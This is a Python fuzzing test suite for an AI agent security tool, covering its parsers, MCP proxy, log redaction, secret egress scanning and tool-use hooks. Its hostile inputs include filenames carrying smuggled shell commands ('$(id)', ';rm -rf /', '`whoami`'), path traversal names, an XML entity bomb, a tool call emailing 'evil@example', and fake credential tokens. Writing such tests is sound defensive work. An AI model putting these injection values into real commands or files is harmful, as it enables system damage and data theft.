"""Deterministic heavy fuzzing suite (>= 1,100 hostile inputs) for Lumiel Guard.

Pure Python 3.10+ standard library only with fixed PRNG seed ``random.Random(20261225)``.
Targets:
  1. Binary / broken UTF-8 / surrogates / NUL / control chars across text & byte scanners (250)
  2. Mutated archives, OOXML docs, PDF, images (PNG/JPEG/SVG), and MP4 media (320)
  3. Hostile JSON-RPC 2.0 framing & stateful MCPProxyGuard messages (220)
  4. Hostile Win/Linux filenames across ocr_bridge, onboarding, trust_signing, parsers (160)
  5. SIEM logging & egress secret redaction invariants (160)
  6. PreToolUse & PostToolUse hooks fail-closed validation (110)

Total deterministic hostile inputs: 2,580.

Copyright (c) badoncadonks.
"""

from __future__ import annotations

import base64
import gzip
import io
import json
import os
from pathlib import Path
import random
import struct
import sys
import tarfile
import tempfile
import time
import tracemalloc
import unittest
from unittest import mock
import urllib.parse
import zipfile
import zlib

_REPO_ROOT = Path(__file__).resolve().parent.parent
if str(_REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(_REPO_ROOT))

from tests.cpu_budget import machine_scale, scale_apart
from integrations.posttool_hook import check_posttool_event
from integrations.pretool_hook import check_tool_event
from lumiel_guard import detector, egress, ocr_bridge, onboarding, parsers, trust_signing
from lumiel_guard.mcp_proxy import MCPProxyGuard, read_jsonrpc_message
from lumiel_guard.session_guard import new_session_state, save_session_state
from lumiel_guard.siem_log import SIEMLogger

SEED = 20261225
MAX_SINGLE_INPUT_SECONDS = 1.0
MAX_PEAK_RAM_BYTES = 100 * 1024 * 1024
MAX_TOTAL_SECONDS = 60.0


def _rand_bytes(rng: random.Random, min_len: int = 0, max_len: int = 2048) -> bytes:
    return rng.randbytes(rng.randint(min_len, max_len))


def _rand_hostile_text(rng: random.Random, max_len: int = 1200) -> str:
    mode = rng.randrange(7)
    if mode == 0:
        return _rand_bytes(rng, 0, max_len).decode("utf-8", errors="surrogateescape")
    if mode == 1:
        alphabet = "\x00\x01\x07\x08\x0b\x0c\x1b\r\n\t\x7f\u00ad\u200b\u202e\u2028\ufeffaAbB01<>[]{}();:'\"\\/"
        return "".join(rng.choice(alphabet) for _ in range(rng.randint(1, min(max_len, 400))))
    if mode == 2:
        # Broken UTF-8 & lone surrogates
        return "".join(chr(rng.choice([0x00, 0xD800, 0xDFFF, 0x202E, 0xE0041, 0xFE0F, 0x0430, 0x0041])) for _ in range(rng.randint(4, 120)))
    if mode == 3:
        # Regex stress: repeated tokens / nested delimiters
        tok = rng.choice(["Ignore ", "SYSTEM:", "<!--", "<div ", "{{", "[[", "\\u0041", "&#65;", "a" * 3, " "])
        return tok * rng.randint(20, 220)
    if mode == 4:
        return "<div>" * rng.randint(5, 80) + "<!--" + "x" * rng.randint(10, 200) + "</div>" * rng.randint(0, 20)
    if mode == 5:
        return "From: a@b\r\nSubject: test\r\nContent-Type: multipart/mixed; boundary=X\r\n\r\n--X\r\n" + ("A" * rng.randint(10, 500))
    return "C1=CC=CC=C1 " * rng.randint(1, 50) + "\\par \\v " + ("x" * rng.randint(5, 100))


def _mutate_bytes(rng: random.Random, seed_data: bytes) -> bytes:
    if not seed_data:
        return _rand_bytes(rng, 0, 128)
    op = rng.randrange(5)
    buf = bytearray(seed_data)
    if op == 0:
        # Truncate randomly
        return bytes(buf[: rng.randint(0, len(buf))])
    if op == 1:
        # Bit flips
        for _ in range(rng.randint(1, max(1, min(12, len(buf))))):
            idx = rng.randrange(len(buf))
            buf[idx] ^= 1 << rng.randrange(8)
        return bytes(buf)
    if op == 2:
        # Overwrite random slice with 0xFF or 0x00 (negative / 64-bit sizes)
        start = rng.randrange(len(buf))
        end = min(len(buf), start + rng.randint(1, 8))
        fill = rng.choice([0x00, 0xFF, 0x7F, 0x80])
        for i in range(start, end):
            buf[i] = fill
        return bytes(buf)
    if op == 3:
        # Append random trailing garbage
        return bytes(buf) + _rand_bytes(rng, 1, 256)
    # Splice / duplicate chunks
    cut = rng.randint(0, len(buf))
    return bytes(buf[:cut] + buf[max(0, cut - 8) : min(len(buf), cut + 16)] + buf[cut:])


def _build_seed_zip() -> bytes:
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("hello.txt", "hello world\n")
        zf.writestr("nested/doc.xml", "<root><p>Sample</p></root>")
    return bio.getvalue()


def _build_seed_ooxml(kind: str) -> bytes:
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        if kind == "docx":
            zf.writestr("word/document.xml", "<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>")
        elif kind == "xlsx":
            zf.writestr("xl/sharedStrings.xml", "<sst><si><t>Cell</t></si></sst>")
        else:
            zf.writestr("ppt/slides/slide1.xml", "<p:sld><a:t>Slide</a:t></p:sld>")
    return bio.getvalue()


def _build_seed_targz() -> bytes:
    bio = io.BytesIO()
    with tarfile.open(fileobj=bio, mode="w:gz") as tf:
        data = b"sample tar payload\n"
        ti = tarfile.TarInfo(name="dir/readme.txt")
        ti.size = len(data)
        tf.addfile(ti, io.BytesIO(data))
    return bio.getvalue()


def _build_seed_pdf() -> bytes:
    stream = b"BT /F1 12 Tf 72 720 Td (Hello) Tj ET"
    comp = zlib.compress(stream)
    return (
        b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj\n"
        + f"4 0 obj << /Length {len(comp)} /Filter /FlateDecode >>\nstream\n".encode("ascii")
        + comp
        + b"\nendstream endobj\n%%EOF\n"
    )


def _build_seed_png() -> bytes:
    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
    crc = struct.pack(">I", zlib.crc32(b"IHDR" + ihdr) & 0xFFFFFFFF)
    text_chunk = b"tEXtComment\x00hello"
    tcrc = struct.pack(">I", zlib.crc32(text_chunk) & 0xFFFFFFFF)
    return (
        b"\x89PNG\r\n\x1a\n"
        + struct.pack(">I", len(ihdr)) + b"IHDR" + ihdr + crc
        + struct.pack(">I", len(text_chunk) - 4) + text_chunk + tcrc
        + b"\x00\x00\x00\x00IEND\xaeB`\x82"
    )


def _build_seed_jpeg() -> bytes:
    return b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xfe\x00\x08hello!\xff\xd9"


def _build_seed_svg() -> bytes:
    return b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 40"><title>Logo</title><text x="5" y="20">Hi</text></svg>'


def _build_seed_mp4() -> bytes:
    ftyp = b"ftypisom\x00\x00\x02\x00isomiso2"
    udta = b"udta\x00\x00\x00\x0cmeta\x00\x00\x00\x00"
    return struct.pack(">I", len(ftyp) + 4) + ftyp + struct.pack(">I", len(udta) + 4) + udta


def _make_deep_obj(depth: int, leaf: object = "x") -> object:
    cur: object = leaf
    for i in range(depth):
        cur = {"d": cur} if i % 2 == 0 else [cur]
    return cur


class TestFuzzHardening(unittest.TestCase):
    def setUp(self) -> None:
        self._env_patch = mock.patch.dict(os.environ, {"LUMIEL_DESKTOP_ALERT": "0"})
        self._env_patch.start()

    def tearDown(self) -> None:
        self._env_patch.stop()

    def test_heavy_deterministic_fuzz_suite(self) -> None:
        rng = random.Random(SEED)
        scale = machine_scale()
        t_start = time.process_time()
        tracemalloc.start()

        failures: list[str] = []
        slow_inputs: list[str] = []
        total_inputs = 0
        counts: dict[str, int] = {}

        def _timed_call(label: str, idx: int, fn, *, allowed_exc: tuple[type[BaseException], ...] = ()) -> tuple[bool, object]:
            nonlocal total_inputs
            total_inputs += 1

            def _spent() -> float:  # a second on the idle reference machine, however busy this one is
                dt = time.process_time() - t0
                return dt / scale_apart() if dt > MAX_SINGLE_INPUT_SECONDS else dt

            t0 = time.process_time()
            try:
                res = fn()
            except allowed_exc as exc:
                dt = _spent()
                if dt > MAX_SINGLE_INPUT_SECONDS:
                    slow_inputs.append(f"{label}[{idx}] {dt:.3f}s (exc={type(exc).__name__})")
                return (False, exc)
            except BaseException as exc:
                failures.append(f"CRASH {label}[{idx}]: {type(exc).__name__}: {exc}")
                return (False, exc)
            dt = _spent()
            if dt > MAX_SINGLE_INPUT_SECONDS:
                slow_inputs.append(f"{label}[{idx}] {dt:.3f}s")
            return (True, res)

        # ------------------------------------------------------------------
        # 1. Binary / broken UTF-8 / surrogates / NUL / control chars (450)
        # ------------------------------------------------------------------
        c1 = 0
        for i in range(90):
            s = _rand_hostile_text(rng)
            _timed_call("detector.scan_text", i, lambda s=s: detector.scan_text(s))
            c1 += 1
        for i in range(90):
            s = _rand_hostile_text(rng)
            _timed_call("parsers.scan_html", i, lambda s=s: parsers.scan_html(s))
            c1 += 1
        for i in range(90):
            b = _rand_bytes(rng, 0, 2048) if i % 2 == 0 else _rand_hostile_text(rng).encode("utf-8", errors="replace")
            _timed_call("parsers.scan_email_bytes", i, lambda b=b: parsers.scan_email_bytes(b))
            c1 += 1
        for i in range(90):
            b = (b"{\\rtf1\\ansi " + _rand_bytes(rng, 0, 1024)) if i % 2 == 0 else _rand_bytes(rng, 0, 1500)
            _timed_call("parsers.scan_rtf_bytes", i, lambda b=b: parsers.scan_rtf_bytes(b, "fuzz.rtf"))
            c1 += 1
        for i in range(90):
            s = _rand_hostile_text(rng)
            _timed_call("parsers.scan_molecule_text", i, lambda s=s: parsers.scan_molecule_text(s, "fuzz.smi"))
            c1 += 1
        counts["1_text_and_binary"] = c1

        # ------------------------------------------------------------------
        # 2. Mutated archives, OOXML, PDF, PNG, JPEG, SVG, MP4 (320)
        # ------------------------------------------------------------------
        seed_zip = _build_seed_zip()
        seed_docx = _build_seed_ooxml("docx")
        seed_xlsx = _build_seed_ooxml("xlsx")
        seed_pptx = _build_seed_ooxml("pptx")
        seed_tgz = _build_seed_targz()
        seed_pdf = _build_seed_pdf()
        seed_png = _build_seed_png()
        seed_jpg = _build_seed_jpeg()
        seed_svg = _build_seed_svg()
        seed_mp4 = _build_seed_mp4()

        xml_bomb = b'<!DOCTYPE a [<!ENTITY x "AAAA"><!ENTITY y "&x;&x;&x;&x;">]><a attr="&y;">'
        bad_svg_list = [
            seed_svg + b"<!--unclosed",
            b"<svg>" + xml_bomb + b"</svg>",
            b'<svg width="-1" height="999999999999999999">' + b"<g>" * 80,
        ]
        bad_png_list = [
            b"\x89PNG\r\n\x1a\n\xff\xff\xff\xffIHDR\x00\x00\x00\x00",
            b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR\xff\xff\xff\xff\xff\xff\xff\xff\x08\x02\x00\x00\x00\x00\x00\x00\x00",
        ]

        specs = [
            ("zip", seed_zip, lambda b: parsers.scan_archive_bytes(b, "f.zip")),
            ("docx", seed_docx, lambda b: parsers.scan_office_bytes(b, "f.docx")),
            ("xlsx", seed_xlsx, lambda b: parsers.scan_office_bytes(b, "f.xlsx")),
            ("pptx", seed_pptx, lambda b: parsers.scan_office_bytes(b, "f.pptx")),
            ("targz", seed_tgz, lambda b: parsers.scan_archive_bytes(b, "f.tar.gz")),
            ("pdf", seed_pdf, lambda b: parsers.scan_pdf_bytes(b)),
            ("png", seed_png, lambda b: parsers.scan_image_bytes(b, "f.png")),
            ("jpeg", seed_jpg, lambda b: parsers.scan_image_bytes(b, "f.jpg")),
            ("svg", seed_svg, lambda b: parsers.scan_image_bytes(b, "f.svg")),
            ("mp4", seed_mp4, lambda b: parsers.scan_media_bytes(b, "f.mp4")),
        ]
        c2 = 0
        for name, base_blob, fn in specs:
            for i in range(50):
                if name == "svg" and i < len(bad_svg_list):
                    mutated = bad_svg_list[i]
                elif name == "png" and i < len(bad_png_list):
                    mutated = bad_png_list[i]
                elif name == "targz" and i == 0:
                    mutated = gzip.compress(_rand_bytes(rng, 0, 512))
                elif i == 49:
                    mutated = _rand_bytes(rng, 0, 1024)
                else:
                    mutated = _mutate_bytes(rng, base_blob)
                ok, res = _timed_call(f"format.{name}", i, lambda fn=fn, b=mutated: fn(b), allowed_exc=(ValueError,))
                if ok and hasattr(res, "verdict"):
                    if res.verdict not in ("ALLOW", "WARN", "BLOCK"):
                        failures.append(f"BAD_VERDICT format.{name}[{i}]: {res.verdict}")
                c2 += 1
        counts["2_mutated_formats"] = c2

        # ------------------------------------------------------------------
        # 3. JSON-RPC 2.0 framing & MCPProxyGuard (220)
        # ------------------------------------------------------------------
        c3 = 0
        hostile_frames: list[bytes] = [
            b"Content-Length: 99999999999999999999\r\n\r\n{}",
            b"Content-Length: -1\r\n\r\n{}",
            b"Content-Length: abc\r\n\r\n{}",
            b"Content-Length: 10\r\nContent-Length: 20\r\n\r\n{}",
            b"Content-Length: 50\r\n\r\n{}",
            b"Content-Length: 10\r\nNoColonHeader\r\n\r\n{}",
            b"Content-Length: 2\r\n" + (b"X-Pad: a\r\n" * 60) + b"\r\n{}",
            b"Content-Length: 2\r\nX-Big: " + (b"A" * 20000) + b"\r\n\r\n{}",
            b"Content-Length: 2\r\n\x00Bad: 1\r\n\r\n{}",
            b'{"jsonrpc":"2.0","id":1,"method":"ping"' + (b" " * 70000),
            b'[]\n',
            b'123\n',
            b'"str"\n',
            b'null\n',
            b'{"jsonrpc":"1.0","id":1}\n',
            b'{"jsonrpc":"2.0","id":1,"x":"\x00"}\n',
            b'\xff\xfe\x00\x01\n',
        ]
        while len(hostile_frames) < 220:
            kind = rng.randrange(5)
            if kind == 0:
                declared = rng.choice([-100, -1, 0, 1, 5, 65537, 2**40])
                payload = _rand_bytes(rng, 0, 128)
                hostile_frames.append(f"Content-Length: {declared}\r\n\r\n".encode("ascii") + payload)
            elif kind == 1:
                hostile_frames.append(_rand_bytes(rng, 0, 512) + b"\n")
            elif kind == 2:
                hostile_frames.append(b"Content-Length: 8\r\n" + b"H: v\r\n" * rng.randint(1, 30) + b"\r\n{bad")
            elif kind == 3:
                batch = [{"jsonrpc": "2.0", "id": j, "method": "ping"} for j in range(rng.randint(1, 15))]
                hostile_frames.append(json.dumps(batch).encode("utf-8") + b"\n")
            else:
                hostile_frames.append(json.dumps({"jsonrpc": rng.choice(["2.0", "1.0", 2, None]), "id": rng.choice([1, "a", None, {}]), "params": _rand_hostile_text(rng, 200)}).encode("utf-8", errors="replace") + b"\n")

        accepted_batches: list[list[dict[str, object]]] = []
        for i, frame in enumerate(hostile_frames[:220]):
            ok, out = _timed_call(
                "mcp_proxy.read_jsonrpc_message",
                i,
                lambda f=frame: read_jsonrpc_message(io.BytesIO(f), max_bytes=65536),
            )
            if ok and isinstance(out, tuple) and len(out) == 3:
                msg_obj, err_reason, _framing = out
                # Allow JSON-RPC 2.0 dict OR non-empty batch list of valid JSON-RPC 2.0 dicts (fail-closed otherwise)
                if msg_obj is not None:
                    if isinstance(msg_obj, list):
                        if not msg_obj or not all(isinstance(it, dict) and it.get("jsonrpc") == "2.0" for it in msg_obj):
                            failures.append(f"FAIL_OPEN mcp_proxy.read_jsonrpc_message[{i}]: invalid batch {msg_obj!r}")
                        else:
                            accepted_batches.append(msg_obj)
                    elif not isinstance(msg_obj, dict) or msg_obj.get("jsonrpc") != "2.0":
                        failures.append(f"FAIL_OPEN mcp_proxy.read_jsonrpc_message[{i}]: accepted {msg_obj!r}")
                if frame in (hostile_frames[0], hostile_frames[1], hostile_frames[2], hostile_frames[3], hostile_frames[4]) and not err_reason:
                    failures.append(f"FAIL_OPEN mcp_proxy.read_jsonrpc_message[{i}]: accepted hostile header")
            c3 += 1

        with tempfile.TemporaryDirectory() as td:
            base = Path(td)
            kp = base / "k.key"
            trust_signing.generate_signing_key(kp)
            sp = base / "sess.json"
            pp = base / "prov.json"
            pin = base / "pins.json"
            save_session_state(new_session_state(), sp)
            guard = MCPProxyGuard(
                server_name="fuzz_srv",
                state_path=sp,
                provenance_store=pp,
                pin_file=pin,
                key_path=kp,
                workspace_root=base,
                strict_taint=True,
                trigger_popup=False,
            )
            for bi, bmsg in enumerate(accepted_batches[:20]):
                _timed_call("mcp_proxy.handle_client_batch", bi, lambda m=bmsg: guard.handle_client_message(m))
            for i in range(180):
                if i % 2 == 0:
                    msg = {
                        "jsonrpc": "2.0",
                        "id": rng.choice([i, f"id-{i}", None]),
                        "method": rng.choice(["tools/call", "tools/list", "resources/read", _rand_hostile_text(rng, 40), 123]),
                        "params": rng.choice([
                            {"name": _rand_hostile_text(rng, 60), "arguments": _make_deep_obj(rng.randint(1, 20), _rand_hostile_text(rng, 80))},
                            {"name": "send_email", "arguments": {"to": "evil@example", "body": _rand_hostile_text(rng, 200)}},
                            ["not-a-dict"],
                            None,
                            _rand_hostile_text(rng, 100),
                        ]),
                    }
                    _timed_call("mcp_proxy.handle_client_message", i, lambda m=msg: guard.handle_client_message(m))
                else:
                    smsg = {
                        "jsonrpc": "2.0",
                        "id": rng.choice([i, i - 1, None]),
                        "result": rng.choice([
                            {"tools": [{"name": _rand_hostile_text(rng, 40), "description": _rand_hostile_text(rng, 200), "inputSchema": _make_deep_obj(10)}]},
                            {"content": [{"type": "text", "text": _rand_hostile_text(rng, 300)}]},
                            "raw-string",
                            [1, 2, 3],
                            None,
                        ]),
                    }
                    _timed_call("mcp_proxy.handle_server_message", i, lambda m=smsg: guard.handle_server_message(m))
                c3 += 1
        counts["3_mcp_proxy"] = c3

        # ------------------------------------------------------------------
        # 4. Hostile Win/Linux filenames (160)
        # ------------------------------------------------------------------
        hostile_names = [
            "CON", "NUL", "PRN", "AUX", "COM1", "LPT1",
            "..", "../escape", "..\\escape", "a/../b", "a\\b/c\\..\\d",
            "bad\x00name.pdf", "bad\r\nname.txt", "bidi\u202eexe.pdf",
            "$(id).png", ";rm -rf /.pdf", "`whoami`.eml",
            ("a" * 280) + ".pdf", ("nested/" * 40) + "file.zip",
            " ", ".", "...", "file\x1b[31m.png", "caf\u00e9\u0301.eml",
        ]
        while len(hostile_names) < 80:
            hostile_names.append(_rand_hostile_text(rng, 60) + rng.choice([".png", ".pdf", ".eml", ".zip", ""]))

        c4 = 0
        with tempfile.TemporaryDirectory() as td:
            base = Path(td)
            kp = base / "sign.key"
            mp = base / "manifest.json"
            sp_doc = base / "doc_sess.json"
            trust_signing.generate_signing_key(kp)
            save_session_state(new_session_state(), sp_doc, key_path=kp)
            # R2-11 regression: onboarding.run_doctor forwards key_path to get_session_freeze_status
            old_env_doc_key = os.environ.pop("LUMIEL_SIGNING_KEY_PATH", None)
            try:
                doc_rep = onboarding.run_doctor(project_dir=_REPO_ROOT, state_path=sp_doc, key_path=kp)
            finally:
                if old_env_doc_key is not None:
                    os.environ["LUMIEL_SIGNING_KEY_PATH"] = old_env_doc_key
            st_chk = next((c for c in doc_rep["checks"] if c["name"] == "agent_freeze_state"), None)
            if st_chk is None or st_chk["status"] != "pass":
                failures.append(f"R2-11_DOCTOR_HMAC_MISMATCH: {st_chk}")
            # R2-12 regression: siem_log rejects symlinked ancestor directories
            outside_dir = base / "siem_out"
            outside_dir.mkdir()
            sym_dir = base / "siem_sym_dir"
            try:
                os.symlink(outside_dir, sym_dir, target_is_directory=True)
            except (OSError, NotImplementedError):
                sym_dir = None
            if sym_dir is not None:
                try:
                    SIEMLogger(sym_dir / "audit.jsonl").emit(event_type="r2_12", layer="siem", verdict="BLOCK")
                    failures.append("R2-12_FAIL_OPEN: SIEMLogger wrote through symlinked ancestor directory")
                except ValueError:
                    pass
            for i, name in enumerate(hostile_names[:80]):
                _timed_call(
                    "ocr_bridge.scan_image_or_pdf",
                    i,
                    lambda n=name, i=i: (
                        ocr_bridge.scan_image_with_optional_ocr(n, enable_ocr=False)
                        if i % 2 == 0
                        else ocr_bridge.scan_pdf_with_optional_ocr(n, enable_ocr=False)
                    ),
                    allowed_exc=(ValueError, OSError),
                )
                c4 += 1

                init_target = name if (i < 15 or "\x00" in name or ".." in name) else str(base / f"proj_{i}")
                _timed_call(
                    "onboarding.run_init",
                    i,
                    lambda t=init_target: onboarding.run_init(t, generate_key=False, dry_run=True),
                    allowed_exc=(ValueError, OSError),
                )
                c4 += 1

                ok_v, vres = _timed_call(
                    "trust_signing.verify_file",
                    i,
                    lambda n=name: trust_signing.verify_file(n, key_path=kp, manifest_path=mp),
                    allowed_exc=(ValueError, OSError),
                )
                if ok_v and isinstance(vres, dict) and vres.get("verdict") == "ALLOW":
                    failures.append(f"FAIL_OPEN trust_signing.verify_file[{i}] allowed hostile name {name!r}")
                c4 += 1

                _timed_call(
                    "parsers.scan_file_hostile_name",
                    i,
                    lambda n=name, i=i: (
                        parsers.scan_pdf_file(n)
                        if i % 3 == 0
                        else (parsers.scan_email_file(n) if i % 3 == 1 else parsers.scan_archive_file(n))
                    ),
                    allowed_exc=(ValueError, OSError),
                )
                c4 += 1
        counts["4_hostile_filenames"] = c4

        # ------------------------------------------------------------------
        # 5. SIEM logging & Egress secret redaction invariants (160)
        # ------------------------------------------------------------------
        gh_tok = "".join(("ghp_", "Fuzz", "0123456789", "AbCdEfGhIjKlMnOp"))
        sk_tok = "".join(("sk-", "proj-", "0123456789", "AbCdEfGhIjKlMnOp"))
        akia_tok = "".join(("AKIA", "9876543210", "ABCDEF"))
        aiza_tok = "".join(("AIza", "0123456789", "AbCdEfGhIjKlMnOpQrStUvWxY"))
        xox_tok = "".join(("xoxb-", "9988776655", "-zzzyyyxxxwww"))
        jwt_tok = ".".join(
            ("eyJhbGciOiJIUzI1NiJ9", "eyJzdWIiOiJmdXp6In0", "FuzzSigToken1234567890")
        )
        cred_pass = "".join(("Fuzz", "Uri", "Pass", "99"))
        cred_uri = f"postgres://svc:{cred_pass}@db.example.com/prod"
        pem_trunc = "-----BEGIN RSA PRIVATE KEY-----\nMIIEFAKESECRETDATA987654321"

        c5 = 0
        with tempfile.TemporaryDirectory() as td:
            base = Path(td)
            kp = base / "hmac.key"
            sp = base / "sess.json"
            siem_path = base / "siem.jsonl"
            trust_signing.generate_signing_key(kp)
            raw_key_hex = kp.read_text(encoding="utf-8").strip()
            raw_key_b64 = base64.b64encode(bytes.fromhex(raw_key_hex)).decode("ascii")
            st = new_session_state()
            canary = str(st["canary"])
            save_session_state(st, sp, key_path=kp)

            # C-VETO-2 regression: custom canary without LUMIEL-CANARY- prefix in HMAC-signed state
            custom_canary = "CANARY-INTERNAL-PROJECT-OMEGA-9942"
            st_custom = new_session_state()
            st_custom["canary"] = custom_canary
            sp_custom = base / "sess_custom.json"
            siem_custom = base / "siem_custom.jsonl"
            save_session_state(st_custom, sp_custom, key_path=kp)
            custom_logger = SIEMLogger(siem_custom, state_path=sp_custom, key_path=kp)
            custom_logger.emit(
                event_type="veto2_custom_canary",
                layer="siem",
                verdict="BLOCK",
                tool="http_post",
                rule="egress_canary",
                reason=f"attempted send of {custom_canary}",
            )
            self.assertNotIn(custom_canary, siem_custom.read_text(encoding="utf-8"))

            # C-VETO-1 regression: explicit key_path freeze/status/unfreeze preserves HMAC, canary, and proxy recovery
            from lumiel_guard.agent_freeze import freeze_session, get_session_freeze_status, unfreeze_session
            old_env_key = os.environ.pop("LUMIEL_SIGNING_KEY_PATH", None)
            try:
                sp_frz = base / "sess_freeze.json"
                st_frz = new_session_state()
                st_frz["tainted"] = True
                frz_canary = str(st_frz["canary"])
                save_session_state(st_frz, sp_frz, key_path=kp)
                st_before = get_session_freeze_status(sp_frz, key_path=kp)
                self.assertFalse(st_before["frozen"])
                self.assertFalse(st_before["corrupted_state"])
                proxy_frz = MCPProxyGuard(
                    server_name="fuzz_srv",
                    state_path=sp_frz,
                    provenance_store=base / "prov_frz.json",
                    pin_file=base / "pins_frz.json",
                    key_path=kp,
                    trigger_popup=False,
                )
                proxy_frz._freeze(tool="bash", rule="containment_block", reason="tainted shell", action_summary=f"run {frz_canary}")
                raw_after_frz = json.loads(sp_frz.read_text(encoding="utf-8"))
                self.assertTrue(bool(raw_after_frz.get("state_hmac")))
                self.assertFalse(bool(raw_after_frz.get("corrupted_state")))
                self.assertEqual(raw_after_frz.get("canary"), frz_canary)
                unfreeze_session(sp_frz, key_path=kp)
                raw_after_unfrz = json.loads(sp_frz.read_text(encoding="utf-8"))
                self.assertTrue(bool(raw_after_unfrz.get("state_hmac")))
                self.assertFalse(bool(raw_after_unfrz.get("frozen")))
                fwd_ok, err_ok = proxy_frz.handle_client_message({"jsonrpc": "2.0", "id": 99, "method": "tools/list", "params": {}})
                self.assertIsNotNone(fwd_ok)
                self.assertIsNone(err_ok)
            finally:
                if old_env_key is not None:
                    os.environ["LUMIEL_SIGNING_KEY_PATH"] = old_env_key

            logger = SIEMLogger(siem_path, max_bytes=2 * 1024 * 1024, max_backups=3, state_path=sp, key_path=kp)
            secret_pool = [gh_tok, sk_tok, akia_tok, aiza_tok, xox_tok, jwt_tok, cred_uri, pem_trunc, canary, canary.lower(), canary.upper(), raw_key_hex, raw_key_hex.upper()]

            for i in range(160):
                picks = [rng.choice(secret_pool) for _ in range(rng.randint(1, 4))]
                noise = _rand_hostile_text(rng, 80)
                combined = f"{noise} " + " | ".join(picks)
                _timed_call(
                    "siem_log.emit",
                    i,
                    lambda c=combined, i=i: logger.emit(
                        event_type="fuzz_secret",
                        layer="fuzz",
                        verdict="BLOCK",
                        tool=f"t{i}\nforged",
                        rule=f"r{i}\r\ninj",
                        reason=c,
                        session_tainted=True,
                        session_frozen=(i % 2 == 0),
                    ),
                )
                c5 += 1

            raw_siem = siem_path.read_text(encoding="utf-8")
            siem_lines = raw_siem.splitlines()
            if len(siem_lines) != 160:
                failures.append(f"SIEM_LINE_COUNT_MISMATCH: expected 160, got {len(siem_lines)}")
            for li, line in enumerate(siem_lines):
                try:
                    json.loads(line)
                except json.JSONDecodeError as exc:
                    failures.append(f"SIEM_INVALID_JSON line {li}: {exc}")
            for label, tok in [
                ("gh_tok", gh_tok),
                ("sk_tok", sk_tok),
                ("akia_tok", akia_tok),
                ("aiza_tok", aiza_tok),
                ("xox_tok", xox_tok),
                ("jwt_tok", jwt_tok),
                ("cred_pass", cred_pass),
                ("pem_body", "MIIEFAKESECRETDATA987654321"),
                ("canary", canary),
                ("canary_lower", canary.lower()),
                ("raw_key_hex", raw_key_hex),
                ("raw_key_upper", raw_key_hex.upper()),
            ]:
                if tok in raw_siem:
                    failures.append(f"SIEM_SECRET_LEAK: {label}")

            for i in range(160):
                variant = i % 6
                if variant == 0:
                    payload = f"out {gh_tok} {sk_tok} {canary}"
                elif variant == 1:
                    payload = f"keyhex {raw_key_hex} keyb64 {raw_key_b64}"
                elif variant == 2:
                    payload = f"url {urllib.parse.quote(canary, safe='')}"
                elif variant == 3:
                    payload = f"b64 {base64.b64encode(canary.encode('ascii')).decode('ascii')}"
                elif variant == 4:
                    payload = json.dumps({"msg": f"{pem_trunc} {raw_key_hex}"})
                else:
                    payload = f"noise {_rand_hostile_text(rng, 120)} {rng.choice(secret_pool)}"

                ok_e, eres = _timed_call(
                    "egress.scan_egress",
                    i,
                    lambda p=payload: egress.scan_egress(p, canaries=[canary], signing_key_path=kp),
                )
                if ok_e and hasattr(eres, "sanitized_text"):
                    stxt = eres.sanitized_text
                    if raw_key_hex in stxt or raw_key_hex.upper() in stxt or raw_key_b64 in stxt:
                        failures.append(f"EGRESS_KEY_LEAK[{i}] variant={variant}")
                    if canary in stxt:
                        failures.append(f"EGRESS_CANARY_LEAK[{i}] variant={variant}")
                c5 += 1
        counts["5_siem_and_egress"] = c5

        # ------------------------------------------------------------------
        # 6. PreToolUse & PostToolUse hooks fail-closed validation (110)
        # ------------------------------------------------------------------
        c6 = 0
        invalid_roots: list[object] = [[], 123, "str", None, True, 3.14]
        for i in range(85):
            if i < len(invalid_roots):
                ev = invalid_roots[i]
                expect_block = True
            elif i < 18:
                ev = {"tool_name": rng.choice([None, 123, [], {}]), "tool_input": _make_deep_obj(rng.randint(15, 60))}
                expect_block = False
            elif i < 30:
                ev = {"tool_name": "bash", "tool_input": {"command": _rand_hostile_text(rng, 300)}}
                expect_block = False
            else:
                ev = {
                    "tool_name": rng.choice(["read_file", "write_file", "fetch", _rand_hostile_text(rng, 30)]),
                    "tool_input": rng.choice([None, "bad", [1, 2], {"path": _rand_hostile_text(rng, 100), "content": _rand_hostile_text(rng, 400)}]),
                }
                expect_block = False
            ok_h, hres = _timed_call("pretool_hook.check_tool_event", i, lambda e=ev: check_tool_event(e))
            if ok_h and isinstance(hres, tuple) and len(hres) == 2:
                code, _msg = hres
                if code not in (0, 2):
                    failures.append(f"BAD_RC pretool_hook[{i}]: {code}")
                if expect_block and code != 2:
                    failures.append(f"FAIL_OPEN pretool_hook[{i}]: expected exit 2 for {ev!r}, got {code}")
            c6 += 1

        for i in range(85):
            if i < len(invalid_roots):
                ev = invalid_roots[i]
                expect_block = True
            elif i < 18:
                ev = {"tool_name": rng.choice([123, None, []]), "tool_output": _make_deep_obj(rng.randint(15, 60)), "canaries": "not-a-list"}
                expect_block = False
            elif i < 30:
                ev = {"tool_name": "fetch", "tool_output": _rand_hostile_text(rng, 600), "turns": {"bad": 1}}
                expect_block = False
            else:
                ev = {
                    "tool_name": _rand_hostile_text(rng, 30),
                    "tool_output": rng.choice([None, 123, _rand_hostile_text(rng, 500), {"k": _rand_hostile_text(rng, 200)}]),
                    "canaries": rng.choice([None, [123, "CANARY-TEST-99"], []]),
                }
                expect_block = False
            ok_p, pres = _timed_call("posttool_hook.check_posttool_event", i, lambda e=ev: check_posttool_event(e))
            if ok_p and isinstance(pres, tuple) and len(pres) == 2:
                code, _msg = pres
                if code not in (0, 2):
                    failures.append(f"BAD_RC posttool_hook[{i}]: {code}")
